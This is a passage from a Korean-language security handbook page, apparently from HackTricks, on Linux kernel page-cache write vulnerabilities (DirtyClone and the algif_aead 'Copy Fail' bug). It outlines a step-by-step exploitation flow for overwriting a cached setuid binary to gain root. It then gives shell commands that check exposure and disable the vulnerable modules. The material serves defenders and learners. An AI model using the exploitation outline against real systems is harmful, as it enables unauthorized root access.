따라서 리뷰어가 얻을 교훈은 CVE보다 더 광범위합니다. 작업 전에 복사해야 하는지를 판단할 때 **skb/페이지 메타데이터**에 의존하는 완화책은, 백킹 페이지는 유지하면서 메타데이터를 버리는 **클론/복사 경로**가 있으면 쓰기 프리미티브를 조용히 다시 열 수 있습니다.

일반적인 악용 흐름:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)`를 사용해 비공개 네트워크 네임스페이스 내에서 **`CAP_NET_ADMIN` 획득**
2. 루프백을 활성화하고 `mangle/OUTPUT`에 **netfilter `TEE` 규칙** 설치
3. `NETLINK_XFRM`을 통해 **XFRM ESP 전송 SA** 설치
4. 대상 4바이트 단어를 각각 SA의 `seq_hi` 필드에 인코딩(DirtyFrag의 단어 선택 기법)
5. 분할된 ESP-in-UDP 패킷을 전송해 **TEE 클론**이 `esp_input()`에 도달하고 **제자리에서** 복호화되도록 함
6. 페이지 캐시의 `/usr/bin/su` 사본이나 다른 권한 있는 실행 파일에 공격자가 제어하는 코드가 들어갈 때까지 반복

운영상의 영향은 `AF_ALG` 예시와 같습니다. 디스크의 파일은 그대로 깨끗하지만, `execve()`가 **변조된 페이지 캐시 바이트**를 사용해 루트 권한을 획득합니다.<sup>[[8]](#references)[[9]](#references)</sup>

이 변형의 노출 여부를 확인하는 유용한 방법:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

단기적인 공격 표면 축소도 여기서는 경로별로 달라집니다. `48f6a5356a33`이 포함된 커널로 업그레이드하면 클론 경로가 수정되며, `xt_TEE` 자동 로드를 차단하면 **플래그 세탁 단계**가 제거되고 `esp4` / `esp6`를 차단하면 **복호화 싱크**가 제거됩니다.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>노출 여부 확인 및 탐지

이런 유형의 버그가 의심된다면 디스크 무결성 검사에만 의존하지 마세요. 다음 항목도 확인하세요:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

아래 설정값을 보면 인터페이스를 모듈로 로드할 수 있는지, 아니면 커널에 내장되어 있는지 알 수 있습니다. 암호화 빌드 규칙은 `CONFIG_CRYPTO_USER_API_AEAD`를 `algif_aead`에 연결합니다.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead`를 모듈로 로드하거나 언로드할 수 있습니다
- `CONFIG_CRYPTO_USER_API_AEAD=y`: 인터페이스가 커널에 내장되어 있습니다
- setuid 바이너리는 좋은 표적입니다. 페이지 캐시만 패치해도 로컬 발판을 루트 권한으로 바꾸기에 충분할 수 있기 때문입니다

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>`algif_aead` 경로의 공격 표면 축소

취약한 인터페이스가 로드 가능한 모듈로 제공되는 경우:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

커널에 컴파일되어 내장된 경우, 일부 공개 자료에서는 다음과 같이 init 경로를 차단한다고 보고했습니다:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

이런 완화 방법은 다른 커널 LPE에서도 기억해 둘 가치가 있습니다. 악용이 특정 선택적 인터페이스에 의존한다면, 해당 인터페이스를 비활성화하거나 블랙리스트에 올려 전체 커널 업그레이드가 가능해지기 전에도 악용 경로를 차단할 수 있습니다.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [HTB Bamboo – 사용자 쓰기 가능 PaperCut 디렉터리의 root 실행 스크립트 하이재킹](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: 카피 페일(CVE-2026-31431) 자주 묻는 질문](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [CVE-2026-31431에 관한 Openwall oss-security 공개 공지](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Linux 안정 버전 수정: crypto: algif_aead - 제자리 작업 방식으로 되돌리기](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — CVE-2026-31431 보안 권고](https://copy.fail/)
- [7] [Theori / Xint 기술 분석 글](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [DirtyClone 저장소 / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Linux LPE 변종 DirtyClone(CVE-2026-43503) 분석 및 악용](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Linux 수정: net: skb: `SKBFL_SHARED_FRAG`를 `__pskb_copy_fclone()`에서 보존 (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Linux 이전 완화 조치: 분할된 UDP 패킷에 `SKBFL_SHARED_FRAG` 설정 (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — Debian 매뉴얼 페이지](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Linux 커널 문서](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [MIME 애플리케이션 연결](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [공유 MIME 정보 사양](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [데스크톱 항목 사양](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Kconfig 언어](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Linux 암호화 Makefile](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: Linux 커널 AF_ALG 페이지 캐시 취약점](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB: 넥서스](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [systemd 생성기 문서](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Linux 탐지 엔지니어링: 지속성 메커니즘](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: MakeSense](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
